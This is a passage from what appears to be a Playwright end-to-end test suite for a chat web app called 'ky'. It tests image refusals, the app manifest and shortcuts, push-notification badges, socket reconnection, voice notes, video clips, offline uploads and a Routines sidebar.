  await expect(page.getByRole("button", { name: /^ky: Connected/ })).toBeVisible();
  const side = connections.at(-1)!;
  expect(side.session).not.toBe(connections[0]!.session);
  expect(side.submits).toEqual([]);

  // Back in the main chat, its socket sends the message again, and it runs there.
  await chats.getByRole("button", { name: /^Main chat/ }).click();
  await expect(page.getByText("echo: held for the main chat")).toBeVisible();
  expect(side.submits).toEqual([]);
});

test("refuses an image the stand-in model can't read, never resends it, and warns before sending", async ({ page }) => {
  const { connections } = await network(page);

  const attach = async () => {
    const chooser = page.waitForEvent("filechooser");
    await page.getByRole("button", { name: "Attach images" }).click();
    await (await chooser).setFiles([{ name: "pixel.png", mimeType: "image/png", buffer: PIXEL }]);
    await expect(page.getByRole("list", { name: "Images to send" }).getByRole("img")).toHaveCount(1);
  };

  const cantRead = "GPT OSS 120B can't read images. Pick a model that can in Models, or send text only.";

  await open(page);
  await addAnthropicKey(page);
  await pick(page, "Main agent", /Opus/);
  await pick(page, "Fallback", /^GPT OSS 120B/);

  // Anthropic fails a call and its breaker opens: the page still shows Claude, so only the server, which knows, can refuse.
  await provider(page, "anthropic", false);
  await send(page, "asked while Anthropic is down");
  await expect(chat(page).getByText("echo: asked while Anthropic is down")).toBeVisible();
  await attach();
  await send(page, "what is in this picture");
  await expect(page.getByRole("alert")).toHaveText(cantRead);
  const refused = connections[0]!.submits.at(-1);
  expect(connections[0]!.errors).toEqual([refused]);

  // A dropped socket does not send the refused message again.
  await connections[0]!.route.close();
  await expect.poll(() => connections.length).toBe(2);
  await expect(page.getByRole("button", { name: /^ky: Connected/ })).toBeVisible();
  expect(connections[1]!.submits).toEqual([]);

  // With a text-only main model the page warns before anything is sent.
  await page.reload();
  await pick(page, "Main agent", /^GPT OSS 120B/);
  await attach();
  await expect(page.getByRole("alert")).toHaveText(cantRead);
  await expect(page.getByRole("button", { name: "Send", exact: true })).toBeDisabled();

  // Put the purposes and Anthropic back for the other tests.
  await pick(page, "Main agent", /^Glm 5.3 Flash/);
  await pick(page, "Fallback", /^Glm 5.3 Flash/);
  await provider(page, "anthropic", true);
  await removeAnthropicKey(page);
});

/** Every URL the page asks for that matches, so a test can see when a lazy chunk loads. */
function requested(page: Page, pattern: RegExp): string[] {
  const urls: string[] = [];
  page.on("request", (request) => {
    if (pattern.test(request.url())) urls.push(request.url());
  });

  return urls;
}

test("highlights a code block, loading the highlighter only with the first fence", async ({ page }) => {
  const highlighter = requested(page, /pierre_words_highlights|pierre_highlights|@pierre\/highlights/);
  await open(page);
  const id = crypto.randomUUID().slice(0, 8);
  await send(page, `plain words ${id}`);
  await expect(page.getByText(`echo: plain words ${id}`)).toBeVisible();
  expect(highlighter).toEqual([]);

  await composer(page).fill(`\`\`\`ts\nconst highlighted${id} = 1;\n\`\`\``);
  await composer(page).press("Enter");
  const token = page.getByText(`highlighted${id}`).last();
  await expect(token).toBeVisible();
  await expect.poll(() => highlighter.length).toBeGreaterThan(0);
  // Highlights colors each token inline; plain text has no color of its own.
  await expect
    .poll(() => token.evaluate((element) => element.closest("pre")?.querySelector("span[style*='color']") !== null))
    .toBe(true);
});

test("totals a machine task's changes before loading the diff viewer, and loads it on open", async ({ page }) => {
  const viewer = requested(page, /pierre_diffs|@pierre\/diffs/);
  await open(page);
  await send(page, "machine@webmac [diff] change the code");
  const changes = page.getByRole("button", { name: /^Changes/ }).first();
  await expect(changes).toContainText("2 files");
  await expect(changes).toContainText("+3");
  await expect(changes).toContainText("−1");
  expect(viewer).toEqual([]);

  await changes.click();
  await expect.poll(() => viewer.length).toBeGreaterThan(0);
  const file = page.getByRole("button", { name: /a\.ts/ }).first();
  await file.click();
  await expect(page.getByText("const c = 4;").first()).toBeVisible();
});

test("serves the web app manifest and icons to the Home Screen without signing in", async ({ page, playwright }) => {
  await open(page);
  await expect(page.locator("link[rel=manifest]")).toHaveAttribute("href", "/manifest.webmanifest");

  const stranger = await playwright.request.newContext({ baseURL: process.env.KY_STACK_URL });

  try {
    const manifest = await stranger.get("/manifest.webmanifest", { maxRedirects: 0 });
    expect(manifest.status()).toBe(200);
    expect(await manifest.json()).toMatchObject({ name: "ky", display: "standalone" });
    // Each shortcut opens a page the app has an address for.
    const { shortcuts } = Value.Parse(Type.Object({ shortcuts: Type.Array(Type.Object({ url: Type.String() })) }), await manifest.json());
    expect(shortcuts.map((each) => each.url)).toEqual(["/", "/?skills=all", "/?artifacts=all"]);

    const icon = await stranger.get("/icons/icon-512.png", { maxRedirects: 0 });
    expect(icon.status()).toBe(200);
    expect(icon.headers()["content-type"]).toContain("image/png");

    // Everything else is refused without Access's sign-in.
    const home = await stranger.get("/", { maxRedirects: 0 });
    expect(home.status()).toBe(401);
    expect(await home.text()).toBe(REFUSED);
  } finally {
    await stranger.dispose();
  }
});

test("opens the page each app shortcut names", async ({ page }) => {
  // Each page covers the chat, so there's no connected chat to wait for.
  await signIn(page);
  await page.goto("/?skills=all");
  await expect(page.getByRole("region", { name: "Skills" })).toBeVisible();
  await page.goto("/?artifacts=all");
  await expect(page.getByRole("region", { name: "Artifacts" })).toBeVisible();
});

/** What the PWA tests' stand-ins hold: the launch consumer ky set, and the badge and tray as each side saw them. */
declare global {
  var kyLaunch: (params: { readonly targetURL?: string }) => void;
  var kyCleared: number;
  var kyClosed: string[];
  var kyBadges: (number | "dot" | "clear")[];
  var kyTray: { title: string; body: string; close(): void }[];
  /** public/sw.js's own registration, as its global scope has it. */
  var registration: ServiceWorkerRegistration;
}

test("opens a shortcut launched into an open ky there, without reloading it", async ({ page }) => {
  // Chromium hands an installed app's launch to its open window (the manifest's launch_handler) through launchQueue.
  await page.addInitScript(() => {
    Object.defineProperty(window, "launchQueue", { configurable: true, value: { setConsumer: (consume: typeof globalThis.kyLaunch) => (globalThis.kyLaunch = consume) } });
  });
  await open(page);
  await page.evaluate(() => Object.assign(window, { notReloaded: true }));

  // Another site's address, and the one already open, change nothing.
  await page.evaluate(() => globalThis.kyLaunch({ targetURL: "https://example.com/?skills=all" }));
  await page.evaluate(() => globalThis.kyLaunch({ targetURL: location.href }));
  await expect(page).toHaveURL(/\/$/);

  await page.evaluate(() => globalThis.kyLaunch({ targetURL: `${location.origin}/?skills=all` }));
  await expect(page.getByRole("region", { name: "Skills" })).toBeVisible();
  await expect(page).toHaveURL(/\/\?skills=all$/);

  await page.evaluate(() => globalThis.kyLaunch({ targetURL: `${location.origin}/` }));
  await expect(page.getByRole("region", { name: "Skills" })).toHaveCount(0);
  await expect(page).toHaveURL(/\/$/);
  expect(await page.evaluate(() => "notReloaded" in window)).toBe(true);
});

test("badges the app icon with ky's notifications in the tray, and opening ky reads them", async ({ page, context }) => {
  // The page's side: the badge it clears and the notifications it closes, as headless Chromium shows none.
  await page.addInitScript(() => {
    globalThis.kyCleared = 0;
    globalThis.kyClosed = [];
    Object.defineProperty(navigator, "clearAppBadge", { configurable: true, value: async () => void globalThis.kyCleared++ });
    Object.defineProperty(ServiceWorkerRegistration.prototype, "getNotifications", {
      configurable: true,
      value: async () => ["The pharmacy", "The bakery"].map((title) => ({ close: () => void globalThis.kyClosed.push(title) }))
    });
  });
  await open(page);
  await expect.poll(() => page.evaluate(() => globalThis.kyCleared)).toBe(1);

  // The stack runs Vite's dev server, where ky doesn't register public/sw.js itself.
  const cdp = await context.newCDPSession(page);

  try {
    const registered = new Promise<string>((resolve) =>
      cdp.on("ServiceWorker.workerRegistrationUpdated", ({ registrations }) => {
        const ours = registrations.find((each) => each.scopeURL === new URL("/", page.url()).href && !each.isDeleted);

        if (ours) resolve(ours.registrationId);
      })
    );

    await cdp.send("ServiceWorker.enable");
    await page.evaluate(async () => void (await navigator.serviceWorker.register("/sw.js")));
    const registrationId = await registered;
    const worker = context.serviceWorkers().find((each) => each.url().endsWith("/sw.js")) ?? (await context.waitForEvent("serviceworker"));

    // The worker's side: a stand-in tray for what it shows, and the badge it sets.
    await worker.evaluate(() => {
      globalThis.kyBadges = [];
      globalThis.kyTray = [];
      Object.defineProperty(navigator, "setAppBadge", { configurable: true, value: async (count?: number) => void globalThis.kyBadges.push(count ?? "dot") });
      Object.defineProperty(navigator, "clearAppBadge", { configurable: true, value: async () => void globalThis.kyBadges.push("clear") });
      Object.assign(globalThis.registration, {
        showNotification: async (title: string, options: NotificationOptions) => {
          const shown = { title, body: options.body ?? "", close: () => (globalThis.kyTray = globalThis.kyTray.filter((each) => each !== shown)) };

          globalThis.kyTray.push(shown);
        },
        getNotifications: async () => globalThis.kyTray
      });
    });

    const badges = () => worker.evaluate(() => globalThis.kyBadges);
    // src/push.ts's lines: the title, the chat's address, then the text.
    const push = (data: string) => cdp.send("ServiceWorker.deliverPushMessage", { origin: new URL(page.url()).origin, registrationId, data });

    /** What the browser does when the user taps or swipes away the tray's first notification. */
    const userCloses = (type: "notificationclick" | "notificationclose") =>
      worker.evaluate((kind) => {
        const [first] = globalThis.kyTray;

        if (kind === "notificationclick") first?.close();
        else globalThis.kyTray = globalThis.kyTray.slice(1);
        const waits: Promise<unknown>[] = [];

        // A plain event standing in for the NotificationEvent, which a page or worker can't make.
        self.dispatchEvent(Object.assign(new Event(kind), { notification: first ?? { close: () => {}, data: { url: "/" } }, waitUntil: (wait: Promise<unknown>) => waits.push(wait) }));

        return Promise.allSettled(waits).then(() => undefined);
      }, type);

    await push("ky\n/\nThe pharmacy closes at six today.");
    await expect.poll(badges).toEqual([1]);
    await push("ky\n/\nAnd the bakery at five.");
    await expect.poll(badges).toEqual([1, 2]);
    await push("ky\n/\nAnd the post office at four.");
    await expect.poll(badges).toEqual([1, 2, 3]);

    // Swiped away, tapped: each recounts what is left, and the last one gone clears the badge.
    await userCloses("notificationclose");
    await expect.poll(badges).toEqual([1, 2, 3, 2]);
    await userCloses("notificationclick");
    await expect.poll(badges).toEqual([1, 2, 3, 2, 1]);
    await userCloses("notificationclose");
    await expect.poll(badges).toEqual([1, 2, 3, 2, 1, "clear"]);

    // Coming back to ky reads what is in the tray: the badge goes and so do ky's notifications.
    await switchAway(page, 1_000);
    await expect.poll(() => page.evaluate(() => globalThis.kyCleared)).toBe(2);
    // The first load had no worker registered yet, so nothing to close then.
    await expect.poll(() => page.evaluate(() => globalThis.kyClosed)).toEqual(["The pharmacy", "The bakery"]);

    // A push with nothing readable in it still shows, as ky's, opening the main chat: Safari drops a page's
    // subscription when its pushes show nothing.
    await push("");
    await expect.poll(() => worker.evaluate(() => globalThis.kyTray.map((shown) => shown.title))).toEqual(["ky"]);
  } finally {
    await page.evaluate(async () => void (await navigator.serviceWorker.getRegistration())?.unregister());
    await cdp.detach();
  }
});

/** Hide the page, let `awayMs` pass on its clock, and show it again, as switching apps on a phone does. */
async function switchAway(page: Page, awayMs: number): Promise<void> {
  await page.evaluate((away) => {
    const setVisibility = (state: DocumentVisibilityState) => {
      Object.defineProperty(document, "visibilityState", { configurable: true, get: () => state });
      document.dispatchEvent(new Event("visibilitychange"));
    };

    setVisibility("hidden");
    const now = Date.now.bind(Date);
    Date.now = () => now() + away;
    setVisibility("visible");
  }, awayMs);
}

test("reopens its socket when the page comes back after a while away, not after a glance", async ({ page }) => {
  const { connections } = await network(page);
  await open(page);
  const before = connections.length;

  await switchAway(page, 2_000);
  await expect(page.getByRole("button", { name: /^ky: Connected/ })).toBeVisible();
  expect(connections.length).toBe(before);

  await switchAway(page, 20_000);
  await expect.poll(() => connections.length).toBe(before + 1);
  await expect(page.getByRole("button", { name: /^ky: Connected/ })).toBeVisible();

  const id = crypto.randomUUID().slice(0, 8);
  await send(page, `back again ${id}`);
  await expect(page.getByText(`echo: back again ${id}`)).toBeVisible();
});

test("tells ky on each socket whether the user is looking, so a reply pushes only once they have left", async ({ page }) => {
  const { connections } = await network(page);
  await open(page);
  const said = () => connections.at(-1)?.watching ?? [];

  await expect.poll(said).toEqual([true]);

  // Gone to another app: said as it hides, before iOS would freeze the socket. Back: said again.
  await page.evaluate(() => {
    Object.defineProperty(document, "visibilityState", { configurable: true, get: () => "hidden" });
    document.dispatchEvent(new Event("visibilitychange"));
  });
  await expect.poll(said).toEqual([true, false]);
  await page.evaluate(() => {
    Object.defineProperty(document, "visibilityState", { configurable: true, get: () => "visible" });
    document.dispatchEvent(new Event("visibilitychange"));
  });
  await expect.poll(said).toEqual([true, false, true]);

  // A new socket after a long time away is told too: ky keeps the word per socket.
  const before = connections.length;
  await switchAway(page, 20_000);
  await expect.poll(() => connections.length).toBe(before + 1);
  await expect.poll(said).toEqual([true]);

  // So is another chat's socket.
  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "New side chat" }).click();
  await expect.poll(() => connections.at(-1)?.session ?? null).not.toBeNull();
  await expect.poll(said).toEqual([true]);
});

test("paints the last chat from the cache before the socket answers, then the snapshot replaces it", async ({ page }) => {
  await open(page);
  const id = crypto.randomUUID().slice(0, 8);
  await send(page, `remember me ${id}`);
  await expect(page.getByText(`echo: remember me ${id}`)).toBeVisible();
  // The view is saved once the chat settles, and as the page is hidden.
  await page.evaluate(() => document.dispatchEvent(new Event("visibilitychange")));
  await page.waitForTimeout(800);

  // ky is unreachable: every socket the reloaded page opens is closed at once.
  let reachable = false;
  await page.routeWebSocket(/\/agents\/pi-agent\/me/, (route) => {
    if (reachable) route.connectToServer();
    else void route.close();
  });
  await page.reload();
  await expect(page.getByText(`echo: remember me ${id}`)).toBeVisible();
  await expect(page.getByRole("button", { name: /^ky: Connected/ })).toBeHidden();

  reachable = true;
  await page.reload();
  await expect(page.getByRole("button", { name: /^ky: Connected/ })).toBeVisible();
  await expect(page.getByText(`echo: remember me ${id}`)).toBeVisible();
});

test.describe("voice notes and video", () => {
  // Chromium's stand-in microphone (playwright.config.ts) plays a beep.
  test.use({ permissions: ["microphone"] });

  test("records a voice note, sends a video, and ky plays both back in a card", async ({ page }) => {
    await open(page);
    // Each clip went up before its message; its player plays the file it went up as.
    const fileOf = async (player: Locator) => /\/files\/([0-9a-f]{32})$/.exec((await player.evaluate((element) => element.closest("figure")?.querySelector("audio, video")?.getAttribute("src"))) ?? "")?.[1] ?? "";

    // Record: the strip takes the text's place, with the time and the sound as it comes.
    await page.getByRole("button", { name: "Record a voice note" }).click();
    await expect(page.getByRole("status", { name: /^Recording, 0:0[1-9]/ })).toBeVisible();
    await expect(composer(page)).toBeHidden();

    if (SHOTS) await page.screenshot({ path: `${SHOTS}/voice-recording.png` });

    await page.getByRole("button", { name: "Send voice note" }).click();
    const note = chat(page).getByRole("button", { name: "Play Voice note" });
    await expect(note).toBeVisible();
    await expect(composer(page)).toBeVisible();

    // A video goes up first, then rides with the words.
    const chooser = page.waitForEvent("filechooser");
    await page.getByRole("button", { name: "Attach images, audio or video" }).click();
    await (await chooser).setFiles(`${REPO}/test/web/fixtures/clip.webm`);
    await expect(page.getByRole("list", { name: "Clips to send" }).getByRole("listitem")).toHaveCount(1);
    await expect(page.getByRole("progressbar")).toBeHidden();
    await send(page, "what happens in this one");
    await expect(chat(page).getByRole("figure").getByLabel("clip.webm")).toBeVisible();
    await expect(page.getByRole("list", { name: "Clips to send" })).toBeHidden();

    // ky shows the clips back in a card, by their files.
    const voice = await fileOf(note);
    const video = await fileOf(chat(page).getByRole("figure").getByLabel("clip.webm"));
    expect([voice, video]).toEqual([expect.stringMatching(/^[0-9a-f]{32}$/), expect.stringMatching(/^[0-9a-f]{32}$/)]);

    const ui = {
      title: "Played back",
      blocks: [
        { type: "audio", src: voice, caption: "Your note" },
        { type: "video", src: video, caption: "Your video" }
      ]
    };

    await send(page, `tool ui ${JSON.stringify(ui)}`);

    const card = chat(page).getByRole("region", { name: "Played back" });
    await expect(card.getByRole("button", { name: "Play Your note" })).toBeVisible();
    await expect(card.getByRole("figure").getByLabel("Your video")).toBeVisible();

    await note.click();
    await expect(chat(page).getByRole("button", { name: "Pause Voice note" })).toBeVisible();

    if (SHOTS) await page.screenshot({ path: `${SHOTS}/voice-and-video.png` });

    if (SHOTS) {
      await card.scrollIntoViewIfNeeded();
      await page.screenshot({ path: `${SHOTS}/voice-and-video-card.png` });
    }
  });

  test("keeps a voice note that reaches the 5-minute cap instead of throwing it away", async ({ page }) => {
    await open(page);
    await page.getByRole("button", { name: "Record a voice note" }).click();
    // Wait past the first 1-second MediaRecorder timeslice so audio data has been captured.
    await expect(page.getByRole("status", { name: /^Recording, 0:0[1-9]/ })).toBeVisible();

    // Advance Date.now() past the 5-minute cap so the interval stops the recording on its own.
    await page.evaluate(() => {
      const realNow = Date.now.bind(Date);
      Date.now = () => realNow() + 5 * 60 * 1000;
    });

    // Recording stops on its own and attaches the voice note to the composer, same as clicking Done.
    await expect(composer(page)).toBeVisible();
    const clips = page.getByRole("list", { name: "Clips to send" });
    await expect(clips.getByRole("listitem")).toHaveCount(1);
    await expect(clips).toContainText("Voice note");
    await expect(page.getByRole("progressbar")).toBeHidden();

    // Sending delivers that voice note into the chat.
    await page.getByRole("button", { name: "Send", exact: true }).click();
    await expect(chat(page).getByRole("button", { name: "Play Voice note" })).toBeVisible();
  });

  test("a voice note sent as the user opens another chat leaves that chat's draft alone", async ({ page }) => {
    await open(page);
    const nav = page.getByRole("navigation", { name: "Chats" });
    await nav.getByRole("button", { name: "New side chat" }).click();
    await expect(page).toHaveURL(/\?session=/);
    await composer(page).fill("not to be sent");
    await nav.getByRole("button", { name: /^Main chat/ }).click();

    let release = () => {};

    const held = new Promise<void>((resolve) => (release = resolve));

    await page.route("**/api/media", async (route) => {
      await held;
      await route.continue();
    });

    await page.getByRole("button", { name: "Record a voice note" }).click();
    await expect(page.getByRole("status", { name: /^Recording, 0:0[1-9]/ })).toBeVisible();
    const uploading = page.waitForRequest("**/api/media");
    await page.getByRole("button", { name: "Send voice note", exact: true }).click();
    await uploading;

    await nav.getByRole("button", { name: /^New chat/ }).first().click();
    await expect(composer(page)).toHaveValue("not to be sent");
    const uploaded = page.waitForResponse("**/api/media");
    release();
    await uploaded;
    await expect(composer(page)).toHaveValue("not to be sent");

    // Back in its own chat, the note goes.
    await nav.getByRole("button", { name: /^Main chat/ }).click();
    await expect(chat(page).getByRole("button", { name: "Play Voice note" })).toBeVisible();
  });

  test.describe("a note belongs to the chat it was recorded in", () => {
    const nav = (page: Page) => page.getByRole("navigation", { name: "Chats" });
    const clips = (page: Page) => page.getByRole("list", { name: "Clips to send" }).getByRole("listitem");
    const notes = (page: Page) => chat(page).getByRole("button", { name: "Play Voice note" });
    const strip = (page: Page) => page.getByRole("status", { name: /^Recording/ });
    const sendNote = (page: Page) => page.getByRole("button", { name: "Send voice note", exact: true });

    /** Two new side chats, the second open, and how to go to each. */
    async function twoChats(page: Page) {
      await open(page);
      const made: string[] = [];

      for (let count = 0; count < 2; count++) {
        const before = page.url();
        await nav(page).getByRole("button", { name: "New side chat" }).click();
        await expect(page).not.toHaveURL(before);
        await expect(page).toHaveURL(/\?session=/);
        const words = `chat ${crypto.randomUUID().slice(0, 8)}`;
        await send(page, words);
        await expect(chat(page).getByText(`echo: ${words}`)).toBeVisible();
        made.push(words);
      }

      const go = (words: string) => async () => {
        await nav(page).getByRole("button", { name: new RegExp(`^(Named: )?${words}`) }).first().click();
        await expect(chat(page).getByText(`echo: ${words}`)).toBeVisible();
      };

      return { toFirst: go(made[0]!), toSecond: go(made[1]!), second: made[1]! };
    }

    async function recordNote(page: Page) {
      await page.getByRole("button", { name: "Record a voice note" }).click();
      await expect(page.getByRole("status", { name: /^Recording, 0:0[1-9]/ })).toBeVisible();
    }

    /** Uploads wait until the returned function is called. */
    async function holdUploads(page: Page) {
      let go = () => {};

      const held = new Promise<void>((resolve) => (go = resolve));

      await page.route("**/api/media", async (route) => {
        await held;
        await route.continue();
      });

      return () => go();
    }

    async function sendHeldNote(page: Page) {
      const uploading = page.waitForRequest("**/api/media");
      await sendNote(page).click();
      await uploading;
    }

    test("sent from the strip after the user moved to another chat", async ({ page }) => {
      const { toFirst, toSecond } = await twoChats(page);
      await toFirst();
      await recordNote(page);
      await toSecond();
      await sendNote(page).click();
      await expect(strip(page)).toHaveCount(0);
      await toFirst();
      await expect(notes(page)).toHaveCount(1);
      await toSecond();
      await expect(notes(page)).toHaveCount(0);
      await expect(clips(page)).toHaveCount(0);
    });

    test("sent, and another chat opened in the same moment", async ({ page }) => {
      const { toFirst, toSecond, second } = await twoChats(page);
      await toFirst();
      await recordNote(page);
      const other = nav(page).getByRole("button", { name: new RegExp(`^(Named: )?${second}`) }).first();
      await other.evaluate((row: HTMLElement) => {
        document.querySelector<HTMLElement>('[aria-label="Send voice note"]')?.click();
        row.click();
      });
      await expect(chat(page).getByText(`echo: ${second}`)).toBeVisible();
      await toFirst();
      await expect(notes(page)).toHaveCount(1);
      await toSecond();
      await expect(notes(page)).toHaveCount(0);
      await expect(clips(page)).toHaveCount(0);
    });

    test("two chats' notes both go, though both were still uploading", async ({ page }) => {
      const { toFirst, toSecond } = await twoChats(page);
      const go = await holdUploads(page);

      for (const to of [toFirst, toSecond]) {
        await to();
        await recordNote(page);
        await sendHeldNote(page);
      }

      go();
      await expect(notes(page)).toHaveCount(1);
      await toFirst();
      await expect(notes(page)).toHaveCount(1);
    });

    test("goes while the Desk is open", async ({ page }) => {
      const net = await network(page);
      await twoChats(page);
      const go = await holdUploads(page);
      await recordNote(page);
      await sendHeldNote(page);
      await nav(page).getByRole("button", { name: /^Desk/ }).click();
      await expect(page.getByRole("region", { name: "Desk", exact: true })).toBeVisible();
      const before = net.submitted().length;
      go();
      await expect.poll(() => net.submitted().length).toBe(before + 1);
      await expect(page).toHaveURL(/\?desk/);
    });

    test("is kept when the Desk opens mid-recording", async ({ page }) => {
      const { toSecond } = await twoChats(page);
      await recordNote(page);
      await nav(page).getByRole("button", { name: /^Desk/ }).click();
      await expect(page.getByRole("region", { name: "Desk", exact: true })).toBeVisible();
      await toSecond();
      await expect(clips(page).or(strip(page))).toHaveCount(1);
    });

    test("stays, and holds back the words with it, when its upload fails", async ({ page }) => {
      const net = await network(page);
      await twoChats(page);
      let fail = () => {};

      const held = new Promise<void>((resolve) => (fail = resolve));

      await page.route("**/api/media", async (route) => {
        await held;
        await route.fulfill({ status: 500, body: "no" });
      });
      await recordNote(page);
      await sendHeldNote(page);
      await composer(page).fill("words after the note");
      fail();
      await expect(page.getByRole("alert")).toBeVisible();
      await expect(clips(page)).toHaveCount(1);
      await expect(composer(page)).toHaveValue("words after the note");
      expect(carrying(net.submitted(), "words after the note")).toEqual([]);
    });

    test("isn't cut off by a deploy: the page reloads only after it", async ({ page }) => {
      const sockets: WebSocketRoute[] = [];
      await page.routeWebSocket(/\/agents\/pi-agent\/me/, (socket) => {
        const nth = sockets.push(socket);
        const server = socket.connectToServer();
        socket.onMessage((message) => server.send(message));
        server.onMessage((message) => {
          const frame = decodeServerFrame(String(message));
          socket.send(nth > 1 && frame?.type === "hello" ? JSON.stringify({ ...frame, version: "the-next-deploy" }) : message);
        });
      });
      await open(page);
      await recordNote(page);
      await page.evaluate(() => (document.documentElement.dataset.same = "yes"));
      await sockets.at(-1)!.close();
      await expect.poll(() => sockets.length).toBeGreaterThan(1);
      await expect(page.getByRole("button", { name: /^ky: Connected/ })).toBeVisible();
      await expect(page.getByRole("status", { name: /^Recording, 0:0[4-9]/ })).toBeVisible();
      expect(await page.evaluate(() => document.documentElement.dataset.same)).toBe("yes");
    });
  });

  test("a clip attached offline waits with its message, goes up once ky is back, and the message names its file", async ({ page }) => {
    const net = await network(page);
    await open(page);
    // Offline: the upload can't reach ky either.
    await page.route("**/api/media", (route) => route.abort("internetdisconnected"));
    await net.offline();

    const chooser = page.waitForEvent("filechooser");
    await page.getByRole("button", { name: "Attach images, audio or video" }).click();
    await (await chooser).setFiles(`${REPO}/test/web/fixtures/clip.webm`);
    const clips = page.getByRole("list", { name: "Clips to send" });
    await expect(clips.getByRole("listitem")).toHaveCount(1);
    await expect(clips.getByRole("listitem")).toHaveAttribute("title", "Offline · uploads when ky reconnects");
    await expect(page.getByText("The clip didn't upload")).toHaveCount(0);

    await send(page, "a clip from the tunnel");
    await expect(clips).toBeHidden();
    await expect(waitingList(page).getByText(/a clip from the tunnel · clip\.webm/)).toBeVisible();

    // Kept on the device, bytes and all, through a reload.
    await page.reload();
    await expect(waitingList(page).getByText(/a clip from the tunnel · clip\.webm/)).toBeVisible();

    await page.unroute("**/api/media");
    await net.online();
    const player = chat(page).getByRole("figure").getByLabel("clip.webm").last();
    await expect(chat(page).getByText("a clip from the tunnel", { exact: true })).toBeVisible();
    await expect(player).toBeVisible();
    await expect(waitingList(page)).toHaveCount(0);

    // The message went with the file the upload gave it, which plays from ky.
    const [frame] = carrying(net.submitted(), "a clip from the tunnel");
    const file = /file="([0-9a-f]{32})"/.exec(JSON.stringify(frame?.input))?.[1] ?? "";
    expect((await page.request.get(`/files/${file}`)).status()).toBe(200);
    expect(carrying(net.submitted(), "a clip from the tunnel")).toHaveLength(1);
  });

  test("a video with no picture plays as a voice note, and a sound saves to the device", async ({ page }) => {
    await open(page);
    // A download's sound comes as .webm, which ky files as a video.
    const sound = await readFile(`${REPO}/test/web/fixtures/sound.webm`);

    const reply = await page.evaluate(
      async (bytes) => (await fetch("/api/media", { method: "PUT", headers: { "Content-Type": "video/webm" }, body: new Uint8Array(bytes) })).text(),
      [...sound]
    );

    const id = /"id":"([0-9a-f]{32})"/.exec(reply)?.[1] ?? "";

    await send(page, `tool ui ${JSON.stringify({ title: "Listen later", blocks: [{ type: "video", src: id, caption: "how-to-be-calm.webm" }] })}`);

    const card = chat(page).getByRole("region", { name: "Listen later" });
    await expect(card.getByRole("button", { name: "Play how-to-be-calm.webm" })).toBeVisible();
    await expect(card.locator("video")).toHaveCount(0);

    const save = card.getByRole("link", { name: "Save how-to-be-calm.webm" });
    await expect(save).toHaveAttribute("download", "how-to-be-calm.webm");
    const download = page.waitForEvent("download");
    await save.click();
    expect((await download).suggestedFilename()).toBe("how-to-be-calm.webm");

    if (SHOTS) {
      await card.scrollIntoViewIfNeeded();
      await page.screenshot({ path: `${SHOTS}/sound-as-voice-note.png` });
    }
  });

  test("a voice note plays at the speed the user picked, seeks from the keys, and one at a time", async ({ page }) => {
    await open(page);
    const sound = await readFile(`${REPO}/test/web/fixtures/sound.webm`);

    const reply = await page.evaluate(
      async (bytes) => (await fetch("/api/media", { method: "PUT", headers: { "Content-Type": "audio/webm" }, body: new Uint8Array(bytes) })).text(),
      [...sound]
    );

    const id = /"id":"([0-9a-f]{32})"/.exec(reply)?.[1] ?? "";

    const blocks = [
      { type: "audio", src: id, caption: "First" },
      { type: "audio", src: id, caption: "Second" }
    ];

    await send(page, `tool ui ${JSON.stringify({ title: "Two notes", blocks })}`);
    const card = chat(page).getByRole("region", { name: "Two notes" });

    // The speed steps 1×, 1.5×, 2× and back, and every note keeps the user's pick, after a reload too.
    await card.getByRole("button", { name: "Speed 1×, change" }).first().click();
    await card.getByRole("button", { name: "Speed 1.5×, change" }).first().click();
    await expect(card.getByRole("button", { name: "Speed 2×, change" }).first()).toBeVisible();
    await page.reload();
    await expect(card.getByRole("button", { name: "Speed 2×, change" })).toHaveCount(2);

    // The waveform is a slider: End goes to the end, Home back to the start.
    const seek = card.getByRole("slider", { name: "Seek First" });
    await expect(seek).toHaveAttribute("aria-valuemax", "4");
    await seek.focus();
    await page.keyboard.press("End");
    await expect(seek).toHaveAttribute("aria-valuenow", "4");
    await page.keyboard.press("Home");
    await expect(seek).toHaveAttribute("aria-valuenow", "0");

    // Starting one note stops the other.
    await card.getByRole("button", { name: "Play First" }).click();
    await expect(card.getByRole("button", { name: "Pause First" })).toBeVisible();
    await card.getByRole("button", { name: "Play Second" }).click();
    await expect(card.getByRole("button", { name: "Pause Second" })).toBeVisible();
    await expect(card.getByRole("button", { name: "Play First" })).toBeVisible();
    expect(await card.locator("audio").evaluateAll((players) => players.map((player) => (player instanceof HTMLAudioElement ? player.playbackRate : 0)))).toEqual([2, 2]);

    if (SHOTS) {
      await card.scrollIntoViewIfNeeded();
      await page.screenshot({ path: `${SHOTS}/voice-note-speed.png` });
    }

    await card.getByRole("button", { name: "Speed 2×, change" }).first().click();
  });
});

test("Routines sit by Skills in the sidebar: a row a routine, opened in place for its runs, and Stop while one runs", async ({ page }) => {
  test.setTimeout(120_000);
  await open(page);
  const tag = crypto.randomUUID().slice(0, 6);

  const idOf = async (title: string) => {
    const said = chat(page).getByText(new RegExp(`tool said: Created automation \\w+, "${title}"`));

    return /Created automation (\w+),/.exec((await said.textContent()) ?? "")?.[1] ?? "";
  };

  const digest = `Inbox digest ${tag}`;
  await send(page, `tool automation ${JSON.stringify({ action: "create", title: digest, prompt: "sum up the inbox", cron: "0 9 * * 1-5", createdBy: "user" })}`);
  const digestId = await idOf(digest);
  const triage = `Triage ${tag}`;
  await send(page, `tool automation ${JSON.stringify({ action: "create", title: triage, prompt: "gate", cron: "0 * * * *", createdBy: "user" })}`);
  await idOf(triage);
  const weekly = `Weekly review ${tag}`;
  await send(page, `tool automation ${JSON.stringify({ action: "create", title: weekly, prompt: "review the week", cron: "0 16 * * 5", createdBy: "user" })}`);
  await send(page, `tool automation ${JSON.stringify({ action: "pause", id: await idOf(weekly) })}`);

  const sidebar = page.getByRole("navigation", { name: "Chats" });
  await sidebar.getByRole("button", { name: "Routines" }).click();
  await expect(page).toHaveURL(/routines(&|$)/);
  const routines = page.getByRole("region", { name: "Routines" });
  await expect(routines.getByRole("heading", { name: "Routines" })).toBeVisible();
  await expect(routines.getByRole("listitem", { name: weekly })).toContainText("Paused");
  await expect(routines.getByRole("listitem", { name: digest })).toContainText(/Weekdays · 9:00 AM · Next run in/);

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/routines-list.png` });

  // Opening a row shows its runs in place, and the address names it.
  const digestRow = routines.getByRole("listitem", { name: digest });
